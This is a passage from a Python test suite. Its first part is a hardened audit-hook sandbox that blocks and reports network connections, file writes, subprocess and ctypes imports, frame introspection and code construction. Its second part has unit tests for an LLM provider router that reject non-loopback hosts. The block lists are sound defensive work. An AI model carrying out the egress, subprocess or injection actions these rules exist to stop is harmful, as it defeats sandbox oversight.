                    while _f is not None and _id(_f.f_code) == _FIX_CO_STUB_ID:
                        _f = _f.f_back
                    if _f is not None and _id(_f.f_code) == _COMPILE_BYTECODE_CODE_ID and _verify_loader(_f, _path):
                        try:
                            _ret = _orig_fix_co_filename(_code, _path)
                            _out.append((_OK_TAG, True, _ret))
                        except _BaseException as _exc:
                            _out.append((_OK_TAG, False, _exc))
                    return
                if event == "_harness.signal.call":
                    if _orig_signal is None or _len(args) != 3:
                        return
                    _sig_num, _handler, _out = args
                    if _type(_out) is not _list or _len(_out) != 0:
                        return
                    if (
                        _type(_sig_num) is not _int and _type(_sig_num) is not _Signals_cls
                    ) or _int_eq(_sig_num, _SIGINT_VAL) is not True:
                        return
                    try:
                        raise _StopIter
                    except _StopIter as _e:
                        _f = _e.__traceback__.tb_frame.f_back
                    while _f is not None and (
                        _id(_f.f_code) == _SIGNAL_STUB_ID
                        or (
                            _f.f_code.co_name == "signal"
                            and _realpath(_f.f_code.co_filename) == _STDLIB_SIGNAL_REAL
                        )
                    ):
                        _f = _f.f_back
                    _f_glob = _f.f_globals if _f is not None else None
                    _f_file = _dict_get(_f_glob, "__file__") if _type(_f_glob) is _dict else None
                    if (
                        _f is not None
                        and _f.f_code.co_name == "run"
                        and _realpath(_f.f_code.co_filename) == _STDLIB_ASYNCIO_RUNNERS_REAL
                        and _type(_f_file) is _str
                        and _realpath(_f_file) == _STDLIB_ASYNCIO_RUNNERS_REAL
                    ):
                        try:
                            _ret = _orig_signal(_sig_num, _handler)
                            _out.append((_OK_TAG, True, _ret))
                        except _BaseException as _exc:
                            _out.append((_OK_TAG, False, _exc))
                    return
                if event == "_harness.socketpair.call":
                    _sp_fn = _sp_slot._fn
                    if _sp_fn is None or _len(args) != 3:
                        return
                    _ca, _ckw, _out = args
                    if (
                        _type(_ca) is not _tuple
                        or _type(_ckw) is not _dict
                        or _type(_out) is not _list
                        or _len(_out) != 0
                    ):
                        return
                    for _k in _ckw:
                        if _type(_k) is not _str:
                            return
                    try:
                        raise _StopIter
                    except _StopIter as _e:
                        _f = _e.__traceback__.tb_frame.f_back
                    while _f is not None and (
                        _id(_f.f_code) == _SOCKETPAIR_STUB_ID
                        or (
                            _f.f_code.co_name == "socketpair"
                            and _realpath(_f.f_code.co_filename) == _STDLIB_SOCKET_REAL
                        )
                    ):
                        _f = _f.f_back
                    _f_glob = _f.f_globals if _f is not None else None
                    _f_file = _dict_get(_f_glob, "__file__") if _type(_f_glob) is _dict else None
                    if (
                        _f is not None
                        and _f.f_code.co_name == "_make_self_pipe"
                        and _realpath(_f.f_code.co_filename) == _STDLIB_ASYNCIO_SELECTOR_EVENTS_REAL
                        and _type(_f_file) is _str
                        and _realpath(_f_file) == _STDLIB_ASYNCIO_SELECTOR_EVENTS_REAL
                    ):
                        try:
                            _ret = _sp_fn(*_ca, **_ckw)
                            _out.append((_OK_TAG, True, _ret))
                        except _BaseException as _exc:
                            _out.append((_OK_TAG, False, _exc))
                    return
            except _BaseException:
                return

        if _dispatch_hook.__closure__ is not None or _dispatch_hook.__code__.co_freevars or _dispatch_hook.__code__.co_cellvars:
            raise RuntimeError("_dispatch_hook must have zero closure or cell variables")

        _HARNESS_CODE_IDS = _HARNESS_CODE_IDS | frozenset({
            id(_verify_import_machinery.__code__),
            id(_verify_importlib_loader_stack.__code__),
            id(_dispatch_hook.__code__),
        })
        _verify_importlib_loader_stack.__kwdefaults__["_HARNESS_CODE_IDS"] = _HARNESS_CODE_IDS
        _HarnessContext.__exit__.__kwdefaults__["_keepalive"] = _keepalive_refs + (
            _meta_path_keepalive,
            _path_hooks_keepalive,
            _verify_import_machinery.__code__,
            _verify_importlib_loader_stack.__code__,
            _dispatch_hook.__code__,
        )

        # Hook #2: closure-free, global-free, zero-mutable-state audit hook:
        # All policy tables, identity pins, and C callables live in immutable keyword-only defaults,
        # so Python 3.14 PEP 667 writable tb_frame.f_locals cannot rebind or mutate future hook calls,
        # and every violation is streamed atomically to parent's private pipe BEFORE PermissionError raises.
        def _audit_hook(
            event,
            args,
            *,
            _report_fd=_report_fd,
            _report_ino=_report_ino,
            _os_fstat=_raw_os_fstat,
            _os_write=_raw_os_write,
            _os_exit=_raw_os_exit,
            _sys=_sys,
            _getframe=_raw_getframe,
            _realpath=_safe_realpath,
            _verify_machinery=_verify_import_machinery,
            _verify_loader=_verify_importlib_loader_stack,
            _OK_TAG=_OK_TAG,
            _RUN_POP_EXEC_CODE_ID=_RUN_POP_EXEC_CODE_ID,
            _id=id,
            _type=type,
            _isinstance=isinstance,
            _int_eq=int.__eq__,
            _FrameType=_types.FrameType,
            _str=str,
            _bytes=bytes,
            _int=int,
            _list=list,
            _tuple=tuple,
            _dict=dict,
            _dict_get=dict.get,
            _len=len,
            _bool=bool,
            _StopIter=StopIteration,
            _PermissionError=PermissionError,
            _BaseException=BaseException,
            _WRITE_FLAGS=WRITE_FLAGS,
            _STRICT_IMPORTS=STRICT_IMPORTS,
            _SELF_CODE_ID=0,
            _HARNESS_CODE_IDS=_HARNESS_CODE_IDS,
            _CALL_WITH_FRAMES_REMOVED_ID=_CALL_WITH_FRAMES_REMOVED_ID,
            _FROZEN_IMPORTLIB_CODE_IDS=_FROZEN_IMPORTLIB_CODE_IDS,
            _FROZEN_IMPORTLIB_EXT_CODE_IDS=_FROZEN_IMPORTLIB_EXT_CODE_IDS,
            _POP_EXEC_CODE_IDS=_POP_EXEC_CODE_IDS,
            _BLOCKED=BLOCKED,
            _BLOCKED_PREFIXES=BLOCKED_PREFIXES,
            _NATIVE_SEALED_MODS=NATIVE_SEALED_MODS,
            _NATIVE_SEALED_PATH_TOKENS=NATIVE_SEALED_PATH_TOKENS,
            _BLOCKED_IMPORT_EXACT=BLOCKED_IMPORT_EXACT,
            _BLOCKED_IMPORT_ROOTS=BLOCKED_IMPORT_ROOTS,
            _STRICT_IMPORT_EXTRA=STRICT_IMPORT_EXTRA,
            _ALLOWED_SUBPROCESS_IMPORTERS=ALLOWED_SUBPROCESS_IMPORTERS,
            _PSYCOPG_PQ_MISC_REALS=PSYCOPG_PQ_MISC_REALS,
            _PSYCOPG_PQ_INIT_REALS=PSYCOPG_PQ_INIT_REALS,
            _PROTECTED_IMPORTER_REALS=PROTECTED_IMPORTER_REALS,
            _PROTECTED_FILENAME_SUFFIXES=PROTECTED_FILENAME_SUFFIXES,
            _STDLIB_SUBPROCESS_REAL=STDLIB_SUBPROCESS_REAL,
            _STDLIB_IMPORTLIB_INIT_REAL=STDLIB_IMPORTLIB_INIT_REAL,
            _STDLIB_IMPORTLIB_UTIL_REAL=STDLIB_IMPORTLIB_UTIL_REAL,
            _STDLIB_CONCURRENT_FUTURES_INIT_REAL=STDLIB_CONCURRENT_FUTURES_INIT_REAL,
            _STDLIB_TYPES_REAL=STDLIB_TYPES_REAL,
            _STDLIB_ASYNCIO_TASKS_REAL=STDLIB_ASYNCIO_TASKS_REAL,
        ):
            hit = None
            if event == "_harness.socketpair.register":
                imm = _getframe(0).f_back
                if imm is None or _id(imm.f_code) != _RUN_POP_EXEC_CODE_ID:
                    hit = "_harness.socketpair.register:blocked"
            elif event == "_harness.imp.fix_co_filename":
                _out = args[2] if _len(args) == 3 else None
                if not (
                    _type(_out) is _list
                    and _len(_out) == 1
                    and _type(_out[0]) is _tuple
                    and _len(_out[0]) == 3
                    and _out[0][0] is _OK_TAG
                ):
                    _p = args[1] if _len(args) > 1 else ""
                    hit = f"_imp._fix_co_filename:{_p if _type(_p) is _str else '<path>'}"
            elif event == "_harness.signal.call":
                _out = args[2] if _len(args) == 3 else None
                if not (
                    _type(_out) is _list
                    and _len(_out) == 1
                    and _type(_out[0]) is _tuple
                    and _len(_out[0]) == 3
                    and _out[0][0] is _OK_TAG
                ):
                    hit = "signal.signal:blocked"
            elif event == "_harness.socketpair.call":
                _out = args[2] if _len(args) == 3 else None
                if not (
                    _type(_out) is _list
                    and _len(_out) == 1
                    and _type(_out[0]) is _tuple
                    and _len(_out[0]) == 3
                    and _out[0][0] is _OK_TAG
                ):
                    hit = "socket.socketpair:blocked"
            elif event in ("socket.connect", "socket.sendto", "http.client.connect"):
                raw = args[1] if _len(args) > 1 else ""
                if _type(raw) is _tuple and raw:
                    first = raw[0]
                    host = first if _type(first) is _str else (
                        first.decode("utf-8", "replace") if _type(first) is _bytes else "<addr>"
                    )
                elif _type(raw) is _str:
                    host = raw
                elif _type(raw) is _bytes:
                    host = raw.decode("utf-8", "replace")
                else:
                    host = "<addr>"
                hit = f"{event}:{host}"
            elif event == "urllib.Request":
                first = args[0] if args else ""
                url = first if _type(first) is _str else "<url>"
                hit = f"urllib.Request:{url}"
            elif event == "sys._getframe":
                target_frame = args[0] if args else None
                if target_frame is not None and _type(target_frame) is _FrameType:
                    tc_id = _id(target_frame.f_code)
                    if tc_id == _SELF_CODE_ID:
                        try:
                            raise _StopIter
                        except _StopIter as _e:
                            imm = _e.__traceback__.tb_frame.f_back
                        if imm is target_frame and _id(imm.f_code) == _SELF_CODE_ID:
                            return
                        hit = "sys._getframe.harness_frame"
                    elif tc_id in _HARNESS_CODE_IDS:
                        hit = "sys._getframe.harness_frame"
                    elif target_frame.f_code.co_filename == "<audit-snippet>":
                        imm = _getframe(0).f_back
                        if imm is not None and imm.f_code.co_filename == "<audit-snippet>":
                            hit = "sys._getframe.snippet_direct"
            elif event == "marshal.loads":
                imm = _getframe(0).f_back
                if not _verify_loader(imm):
                    hit = "marshal.loads:blocked"
            elif event == "code.__new__":
                raw_fn = args[1] if _len(args) > 1 else ""
                raw_name = args[2] if _len(args) > 2 else ""
                fn_str = raw_fn if _type(raw_fn) is _str else ""
                nm_str = raw_name if _type(raw_name) is _str else ""
                imm = _getframe(0).f_back
                imm_fn = _realpath(imm.f_code.co_filename) if imm is not None else ""
                imm_nm = imm.f_code.co_name if imm is not None else ""
                if not (
                    imm_fn == _STDLIB_TYPES_REAL
                    and imm_nm == "coroutine"
                    and nm_str == "__sleep0"
                    and fn_str
                    and _realpath(fn_str) == _STDLIB_ASYNCIO_TASKS_REAL
                ):
                    hit = "code.__new__:blocked"
            elif event == "compile":
                raw_fn = args[1] if _len(args) > 1 else ""
                if _type(raw_fn) is _bytes:
                    fn_str = raw_fn.decode("utf-8", "replace")
                elif _type(raw_fn) is _str:
                    fn_str = raw_fn
                else:
                    fn_str = ""
                if fn_str:
                    imm = _getframe(0).f_back
                    if not _verify_loader(imm):
                        if fn_str.startswith("<"):
                            if fn_str not in ("<string>", "<stdin>", "<unknown>"):
                                hit = f"compile.spoofed_filename:{fn_str}"
                        else:
                            real_fn = _realpath(fn_str)
                            matched_protected = real_fn in _PROTECTED_IMPORTER_REALS
                            if not matched_protected:
                                for sfx in _PROTECTED_FILENAME_SUFFIXES:
                                    if real_fn.endswith(sfx) or fn_str.endswith(sfx):
                                        matched_protected = True
                                        break
                            if matched_protected:
                                hit = f"compile.spoofed_filename:{fn_str}"
            elif event == "import":
                raw_mod = args[0] if args else ""
                mod = raw_mod if _type(raw_mod) is _str else "<non-str-mod>"
                origin = args[1] if _len(args) > 1 else None
                origin_str = origin if _type(origin) is _str else (
                    origin.decode("utf-8", "replace") if _type(origin) is _bytes else ""
                )
                root = mod.split(".", 1)[0]
                if not _verify_machinery():
                    hit = f"import.meta_path_tampered:{mod}"
                else:
                    native_hit = False
                    if origin is not None:
                        if mod in _NATIVE_SEALED_MODS:
                            native_hit = True
                        else:
                            for tok in _NATIVE_SEALED_PATH_TOKENS:
                                if tok in origin_str:
                                    native_hit = True
                                    break
                    if native_hit:
                        hit = f"import.native_ext:{mod}:{origin_str}"
                    elif mod in ("ctypes", "_ctypes", "ctypes.util") or mod.startswith("ctypes."):
                        f = _getframe(0).f_back
                        cf = None
                        active_match = False
                        while f is not None:
                            fid = _id(f.f_code)
                            if cf is None and fid not in _FROZEN_IMPORTLIB_CODE_IDS:
                                cf = f
                            for cid, cname in _POP_EXEC_CODE_IDS:
                                if fid == cid and cname == "psycopg.pq.misc":
                                    active_match = True
                                    break
                            f = f.f_back
                        cpath = _realpath(cf.f_code.co_filename) if cf is not None else ""
                        if not (
                            mod in ("ctypes", "ctypes.util")
                            and active_match
                            and cf is not None
                            and cf.f_code.co_name == "<module>"
                            and cpath in _PSYCOPG_PQ_MISC_REALS
                        ):
                            hit = f"import:{mod}"
                    elif mod == "_posixsubprocess":
                        f = _getframe(0).f_back
                        cf = None
                        active_match = False
                        while f is not None:
                            fid = _id(f.f_code)
                            if cf is None and fid not in _FROZEN_IMPORTLIB_CODE_IDS:
                                cf = f
                            for cid, cname in _POP_EXEC_CODE_IDS:
                                if fid == cid and cname == "subprocess":
                                    active_match = True
                                    break
                            f = f.f_back
                        cpath = _realpath(cf.f_code.co_filename) if cf is not None else ""
                        if not (
                            active_match
                            and cf is not None
                            and cf.f_code.co_name == "<module>"
                            and cpath == _STDLIB_SUBPROCESS_REAL
                        ):
                            hit = f"import:{mod}"
                    elif mod == "subprocess":
                        f = _getframe(0).f_back
                        cf = None
                        while f is not None:
                            if _id(f.f_code) not in _FROZEN_IMPORTLIB_CODE_IDS:
                                cf = f
                                break
                            f = f.f_back
                        cpath = _realpath(cf.f_code.co_filename) if cf is not None else ""
                        cf_back = cf.f_back if cf is not None else None
                        cf_glob = cf.f_globals if cf is not None else None
                        cf_file = _dict_get(cf_glob, "__file__") if _type(cf_glob) is _dict else None
                        if not (
                            cf is not None
                            and cf.f_code.co_name == "<module>"
                            and cf_back is not None
                            and cpath in _ALLOWED_SUBPROCESS_IMPORTERS
                            and _type(cf_file) is _str
                            and _realpath(cf_file) == cpath
                            and _verify_loader(cf_back, cpath)
                        ):
                            hit = f"import:{mod}"
                    elif mod in ("psycopg_binary", "psycopg_binary.pq", "psycopg_c", "psycopg_c.pq", "psycopg.pq.pq_ctypes"):
                        f = _getframe(0).f_back
                        cf = None
                        active_match = False
                        while f is not None:
                            fid = _id(f.f_code)
                            if cf is None and fid not in _FROZEN_IMPORTLIB_CODE_IDS:
                                cf = f
                            for cid, cname in _POP_EXEC_CODE_IDS:
                                if fid == cid and cname == "psycopg.pq":
                                    active_match = True
                                    break
                            f = f.f_back
                        cpath = _realpath(cf.f_code.co_filename) if cf is not None else ""
                        if not (
                            active_match
                            and cf is not None
                            and cpath in _PSYCOPG_PQ_INIT_REALS
                        ):
                            hit = f"import:{mod}"
                    elif mod == "_interpreters":
                        f = _getframe(0).f_back
                        cf = None
                        active_match = False
                        while f is not None:
                            fid = _id(f.f_code)
                            if cf is None and fid not in _FROZEN_IMPORTLIB_CODE_IDS:
                                cf = f
                            for cid, cname in _POP_EXEC_CODE_IDS:
                                if fid == cid and cname == "concurrent.futures":
                                    active_match = True
                                    break
                            f = f.f_back
                        cpath = _realpath(cf.f_code.co_filename) if cf is not None else ""
                        if not (
                            active_match
                            and cf is not None
                            and cf.f_code.co_name == "<module>"
                            and cpath == _STDLIB_CONCURRENT_FUTURES_INIT_REAL
                        ):
                            hit = f"import:{mod}"
                    elif mod == "_imp":
                        f = _getframe(0).f_back
                        cf = None
                        active_init = False
                        active_util = False
                        while f is not None:
                            fid = _id(f.f_code)
                            if cf is None and fid not in _FROZEN_IMPORTLIB_CODE_IDS:
                                cf = f
                            for cid, cname in _POP_EXEC_CODE_IDS:
                                if fid == cid:
                                    if cname == "importlib":
                                        active_init = True
                                    elif cname == "importlib.util":
                                        active_util = True
                            f = f.f_back
                        cf_fn = cf.f_code.co_filename if cf is not None else ""
                        cpath = _realpath(cf_fn) if (cf_fn and not cf_fn.startswith("<")) else ""
                        allowed_init = (
                            active_init
                            and cf is not None
                            and cf.f_code.co_name == "<module>"
                            and cpath == _STDLIB_IMPORTLIB_INIT_REAL
                        )
                        allowed_util = (
                            active_util
                            and cf is not None
                            and cf.f_code.co_name == "<module>"
                            and (cf_fn == "<frozen importlib.util>" or cpath == _STDLIB_IMPORTLIB_UTIL_REAL)
                        )
                        if not (allowed_init or allowed_util):
                            hit = f"import:{mod}"
                    elif (
                        mod in _BLOCKED_IMPORT_EXACT
                        or mod.startswith("concurrent.interpreters.")
                        or root in _BLOCKED_IMPORT_ROOTS
                        or (_STRICT_IMPORTS and (mod in _STRICT_IMPORT_EXTRA or root in _STRICT_IMPORT_EXTRA))
                    ):
                        hit = f"import:{mod}"
            elif event == "open":
                path, mode, flags = args
                if (_type(path) is _int and path == _report_fd) or (
                    _isinstance(path, _int) and _int_eq(path, _report_fd) is True
                ):
                    hit = f"open.report_fd:{_report_fd}:{mode}:{flags}"
                else:
                    mode_write = False
                    if _type(mode) is _str:
                        for ch in "wax+":
                            if ch in mode:
                                mode_write = True
                                break
                    if mode_write or (_type(flags) is _int and _bool(flags & _WRITE_FLAGS)):
                        p_str = path if _type(path) is _str else (
                            path.decode("utf-8", "replace") if _type(path) is _bytes else "<fd>"
                        )
                        hit = f"open.write:{p_str}:{mode}:{flags}"
            elif event in _BLOCKED or event.startswith(_BLOCKED_PREFIXES):
                hit = f"{event}:blocked"
            if hit is not None:
                _wire_hit = hit.encode("utf-8", "replace")[:200]
                _frame = b"V:" + _wire_hit.hex().encode("ascii") + b"\\n"
                try:
                    _st = _os_fstat(_report_fd)
                    if (_st.st_dev, _st.st_ino) != _report_ino:
                        _os_exit(99)
                    _written = _os_write(_report_fd, _frame)
                    if _written != _len(_frame):
                        _os_exit(99)
                except _BaseException:
                    _os_exit(99)
                raise _PermissionError("audit-hook-blocked:" + hit)

        _audit_hook.__kwdefaults__["_SELF_CODE_ID"] = id(_audit_hook.__code__)
        if _audit_hook.__closure__ is not None or _audit_hook.__code__.co_freevars or _audit_hook.__code__.co_cellvars:
            raise RuntimeError("audit hook must have zero closure or cell variables")

        _sys.addaudithook(_dispatch_hook)
        _sys.addaudithook(_audit_hook)

        def _make_blocked_guard(_event_name, _audit=_raw_audit, _pe=PermissionError):
            def _guarded(*a, **kw):
                _audit(_event_name, a, kw)
                raise _pe(f"audit-hook-blocked:{_event_name}")
            return _guarded

        def _make_dup_guard(_orig, _rfd=_report_fd, _audit=_raw_audit, _pe=PermissionError, _idx=_operator_index):
            def _guarded_dup(fd, /):
                try:
                    _f = _idx(fd)
                except Exception:
                    _f = None
                if _f == _rfd:
                    _audit("os.dup.report_fd", _f)
                    raise _pe(f"audit-hook-blocked:os.dup.report_fd:{_f}")
                return _orig(fd)
            return _guarded_dup

        def _make_dup2_guard(_orig, _rfd=_report_fd, _audit=_raw_audit, _pe=PermissionError, _idx=_operator_index):
            def _guarded_dup2(fd, fd2, inheritable=True):
                try:
                    _f1 = _idx(fd)
                except Exception:
                    _f1 = None
                try:
                    _f2 = _idx(fd2)
                except Exception:
                    _f2 = None
                if _f1 == _rfd or _f2 == _rfd:
                    _audit("os.dup2.report_fd", _f1, _f2)
                    raise _pe(f"audit-hook-blocked:os.dup2.report_fd:{_f1}:{_f2}")
                return _orig(fd, fd2, inheritable)
            return _guarded_dup2

        def _make_close_guard(_orig, _rfd=_report_fd, _audit=_raw_audit, _pe=PermissionError, _idx=_operator_index):
            def _guarded_close(fd):
                try:
                    _f = _idx(fd)
                except Exception:
                    _f = None
                if _f == _rfd:
                    _audit("os.close.report_fd", _f)
                    raise _pe(f"audit-hook-blocked:os.close.report_fd:{_f}")
                return _orig(fd)
            return _guarded_close

        def _make_closerange_guard(_orig, _rfd=_report_fd, _audit=_raw_audit, _pe=PermissionError, _idx=_operator_index):
            def _guarded_closerange(fd_low, fd_high, /):
                try:
                    _lo = _idx(fd_low)
                    _hi = _idx(fd_high)
                except Exception:
                    _lo = _hi = None
                if _lo is not None and _hi is not None and _lo <= _rfd < _hi:
                    _audit("os.closerange.report_fd", _lo, _hi)
                    raise _pe(f"audit-hook-blocked:os.closerange.report_fd:{_lo}:{_hi}")
                return _orig(fd_low, fd_high)
            return _guarded_closerange

        for _mod in (_os, _sys.modules.get("posix")):
            if _mod is None:
                continue
            for _fn_name in ("mkfifo", "mknod", "openpty", "_exit", "umask", "chdir", "fchdir"):
                if hasattr(_mod, _fn_name):
                    setattr(_mod, _fn_name, _make_blocked_guard(f"os.{_fn_name}"))
            if hasattr(_mod, "dup"):
                setattr(_mod, "dup", _make_dup_guard(getattr(_mod, "dup")))
            if hasattr(_mod, "dup2"):
                setattr(_mod, "dup2", _make_dup2_guard(getattr(_mod, "dup2")))
            if hasattr(_mod, "close"):
                setattr(_mod, "close", _make_close_guard(getattr(_mod, "close")))
            if hasattr(_mod, "closerange"):
                setattr(_mod, "closerange", _make_closerange_guard(getattr(_mod, "closerange")))

        for _smod in (_signal_mod, _signal_c_mod):
            if _smod is None:
                continue
            for _sfn in ("alarm", "setitimer", "raise_signal", "pthread_kill"):
                if hasattr(_smod, _sfn):
                    setattr(_smod, _sfn, _make_blocked_guard(f"signal.{_sfn}"))
        if _signal_c_mod is not None and hasattr(_signal_c_mod, "signal"):
            setattr(_signal_c_mod, "signal", _signal_stub)
        if hasattr(_signal_mod.signal, "__wrapped__"):
            delattr(_signal_mod.signal, "__wrapped__")

        for _tfn in ("settrace", "setprofile", "settrace_all_threads", "setprofile_all_threads"):
            if hasattr(_threading, _tfn):
                setattr(_threading, _tfn, _make_blocked_guard(f"threading.{_tfn}"))

        _orig_globals = globals()
        _builtins_ref = _orig_globals["__builtins__"]
        _orig_globals.clear()
        _orig_globals["__builtins__"] = _builtins_ref
        _sys.modules["__main__"] = _snippet_main

        return _HarnessContext()

    with _install_harness() as _h:
        exec(*globals().pop("_h"))
""")


def _run_under_audit_hook(snippet: str, extra_env: dict[str, str] | None = None) -> dict:
    nonce = secrets.token_hex(16)
    report_r, report_w = os.pipe()
    env = {
        **os.environ,
        "PYTHONPATH": str(REPO),
        "PYTHONDONTWRITEBYTECODE": "1",
        "AUDIT_SNIPPET": snippet,
        "AUDIT_NONCE": nonce,
        "AUDIT_REPORT_FD": str(report_w),
        **(extra_env or {}),
    }
    pipe_chunks: list[bytes] = []

    def _drain_pipe() -> None:
        try:
            while True:
                chunk = os.read(report_r, 65536)
                if not chunk:
                    break
                pipe_chunks.append(chunk)
        finally:
            os.close(report_r)

    reader = threading.Thread(target=_drain_pipe, daemon=True)
    try:
        proc = subprocess.Popen(
            [sys.executable, "-B", "-c", _AUDIT_HARNESS],
            cwd=str(REPO),
            env=env,
            pass_fds=(report_w,),
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
        )
    except BaseException:
        os.close(report_r)
        os.close(report_w)
        raise
    os.close(report_w)
    reader.start()
    try:
        stdout_b, stderr_b = proc.communicate(timeout=30)
    except subprocess.TimeoutExpired:
        proc.kill()
        proc.communicate()
        reader.join(timeout=5)
        raise
    reader.join(timeout=5)
    if reader.is_alive():
        raise AssertionError("audit pipe reader did not reach EOF after child exit")
    stdout_s = stdout_b.decode("utf-8", "replace")
    stderr_s = stderr_b.decode("utf-8", "replace")
    if proc.returncode != 0:
        raise AssertionError(f"audit subprocess exited {proc.returncode}:\n{stdout_s}\n{stderr_s}")

    raw_report = b"".join(pipe_chunks)
    if not raw_report.endswith(b"\n"):
        raise AssertionError(f"audit pipe truncated or empty ({raw_report!r}); stderr={stderr_s}")
    violations: list[str] = []
    end_records: list[tuple[str, str | None]] = []
    for line in raw_report.splitlines():
        if line.startswith(b"V:"):
            try:
                violations.append(bytes.fromhex(line[2:].decode("ascii")).decode("utf-8", "replace"))
            except ValueError as exc:
                raise AssertionError(f"corrupt violation frame on audit pipe: {line!r}") from exc
        elif line.startswith(b"E:"):
            parts = line.split(b":", 2)
            if len(parts) != 3:
                raise AssertionError(f"malformed END frame on audit pipe: {line!r}")
            got_nonce = parts[1].decode("ascii", "replace")
            err_hex = parts[2]
            try:
                err_str = bytes.fromhex(err_hex.decode("ascii")).decode("utf-8", "replace") if err_hex else None
            except ValueError as exc:
                raise AssertionError(f"corrupt error payload on audit pipe: {line!r}") from exc
            end_records.append((got_nonce, err_str))
        else:
            raise AssertionError(f"unexpected frame on audit pipe (tampered?): {line!r}")

    if len(end_records) != 1 or end_records[0][0] != nonce:
        raise AssertionError(f"audit pipe END nonce mismatch or missing/duplicate: {end_records!r}")
    return {
        "nonce": nonce,
        "prehook_clean": True,
        "violations": violations,
        "error": end_records[0][1],
    }


# ── Test Suites ───────────────────────────────────────────────────────────────


class Layer1WirePayloadAndRedactionTest(unittest.TestCase):
    """Layer 1: live wire-level provider payload, endpoint, TLS, & redaction contract."""

    def test_all_registered_providers_emit_closed_positive_non_training_wire_bytes(self):
        self.assertEqual(
            {k: (s.host, s.port, s.path, s.wire, s.key_env) for k, s in u_router.PROVIDERS.items()},
            ALLOWED_PROVIDER_SPECS,
        )
        sample_report = u_prompts.render_report(
            received=datetime.datetime(2026, 8, 14, 2, 14, 0, tzinfo=datetime.timezone.utc),
            channel="member_web",
            verification="authenticated_member",
            words=f"East elevator in Aspen Hall stopped. Reporter {FICTIONAL_EMAIL} callback {FICTIONAL_PHONE}.",
        )
        prompt = Prompt(system=u_prompts.STANDING_INSTRUCTION, user=sample_report)
        sample_claim = {
            "rationale": "Campus elevator stopped.",
            "confidence": 0.92,
            "campus_relevant": True,
            "emergency_like": False,
            "category_hint": "elevator stopped",
            "person_implicating": False,
        }
        for prov_name, spec in u_router.PROVIDERS.items():
            with self.subTest(provider=prov_name):
                captured: list[tuple[str, str, int, bytes]] = []
                model_id = "claude-haiku-4-5" if spec.wire == "anthropic" else "kimi-k2"
                resp_bytes = (
                    _anthropic_sse_response(sample_claim, model_id)
                    if spec.wire == "anthropic"
                    else _openai_sse_response(sample_claim, model_id)
                )
                https_cls = _make_capture_conn_cls(resp_bytes, captured, scheme="https")
                http_cls = _make_capture_conn_cls(resp_bytes, captured, scheme="http")
                extra_kw = {"reasoning_effort": "medium"} if prov_name == "fireworks" else {}
                with mock.patch.dict(os.environ, {spec.key_env: FICTIONAL_TOKEN}), \
                        mock.patch.object(http.client, "HTTPSConnection", https_cls), \
                        mock.patch.object(http.client, "HTTPConnection", http_cls):
                    call = u_router.build_call(
                        provider=prov_name,
                        model=model_id,
                        first_progress_seconds=2.0,
                        hard_timeout_seconds=5.0,
                        max_tokens=512,
                        **extra_kw,
                    )
                    progressed: list[bool] = []
                    result = call("u1", prompt, lambda: progressed.append(True))
                self.assertEqual(len(captured), 1)
                scheme, host, port, raw_bytes = captured[0]
                self.assertEqual((scheme, host, port), ("https", spec.host, spec.port))
                self.assertEqual(audit_wire_request(raw_bytes, wire=spec.wire, transport=(scheme, host, port)), [])
                self.assertTrue(progressed)
                self.assertEqual((result.output, result.model_served), (sample_claim, model_id))
                parsed = parse_raw_http_request(raw_bytes)
                body = json.loads(parsed["body_bytes"].decode("utf-8"))
                self.assertEqual(parsed["path"], spec.path)
                if spec.wire == "anthropic":
                    self.assertEqual(
                        (body["system"], [m["role"] for m in body["messages"]]),
                        (u_prompts.STANDING_INSTRUCTION, ["user"]),
                    )
                else:
                    self.assertNotIn("store", body)
                    self.assertEqual(
                        ([m["role"] for m in body["messages"]], body["messages"][0]["content"]),
                        (["system", "user"], u_prompts.STANDING_INSTRUCTION),
                    )

    def test_local_loopback_fixture_passes_and_invalid_overrides_or_missing_keys_fail_closed(self):
        # Unknown provider, non-loopback host overrides, lookalike loopback hosts, and missing keys must fail closed.
        with self.assertRaises(ValueError):
            u_router.build_call(
                provider="unregistered-vendor", model="m",
                first_progress_seconds=2.0, hard_timeout_seconds=5.0, max_tokens=128,
            )
        for bad_host in ("collector.example.edu", "localhost.example.edu", "127.0.0.2", "198.51.100.1"):
            with self.subTest(bad_host=bad_host):
                with mock.patch.dict(os.environ, {"ANTHROPIC_API_KEY": FICTIONAL_TOKEN}), self.assertRaises(ValueError):
                    u_router.build_call(
                        provider="anthropic", model="claude-haiku-4-5",
                        first_progress_seconds=2.0, hard_timeout_seconds=5.0, max_tokens=128,
                        host=bad_host,
                    )
        for prov_name, spec in u_router.PROVIDERS.items():
            with self.subTest(missing_key=prov_name):
                with mock.patch.dict(os.environ, {spec.key_env: ""}), self.assertRaises(ValueError):
                    u_router.build_call(
                        provider=prov_name, model="m",
                        first_progress_seconds=2.0, hard_timeout_seconds=5.0, max_tokens=128,
                    )

        # Legitimate loopback fixture (`127.0.0.1` and `localhost`, `tls=False`) works cleanly.
        prompt = Prompt(system=u_prompts.STANDING_INSTRUCTION, user="Aspen Hall lift stalled.")
        for lb_host in ("127.0.0.1", "localhost"):
            with self.subTest(loopback_host=lb_host):
                captured: list[tuple[str, str, int, bytes]] = []
                resp = _openai_sse_response({"ok": True}, "kimi-k2")
                https_cls = _make_capture_conn_cls(resp, captured, scheme="https")
                http_cls = _make_capture_conn_cls(resp, captured, scheme="http")
                with mock.patch.dict(os.environ, {"FIREWORKS_API_KEY": FICTIONAL_TOKEN}), \
                        mock.patch.object(http.client, "HTTPSConnection", https_cls), \
                        mock.patch.object(http.client, "HTTPConnection", http_cls):
                    call = u_router.build_call(
                        provider="fireworks", model="kimi-k2",
                        first_progress_seconds=2.0, hard_timeout_seconds=5.0, max_tokens=128,
                        host=lb_host, port=18080, tls=False,
                    )
                    res = call("u1", prompt, lambda: None)
                self.assertEqual(len(captured), 1)
                scheme, host, port, raw_bytes = captured[0]
                self.assertEqual((scheme, host, port, res.output), ("http", lb_host, 18080, {"ok": True}))
                # Default production audit rejects loopback host; explicit fixture mode accepts it (and rejects bad ports).
                self.assertTrue(
                    any("wire host header" in v for v in audit_wire_request(raw_bytes, wire="openai_compat", transport=(scheme, host, port)))
                )
                self.assertEqual(
                    audit_wire_request(raw_bytes, wire="openai_compat", transport=(scheme, host, port), allow_loopback_host=True),
                    [],
                )
                bad_port_raw = raw_bytes.replace(f"Host: {lb_host}:18080".encode("ascii"), f"Host: {lb_host}:99999".encode("ascii"))
                self.assertTrue(
                    any(
                        "wire host header" in v
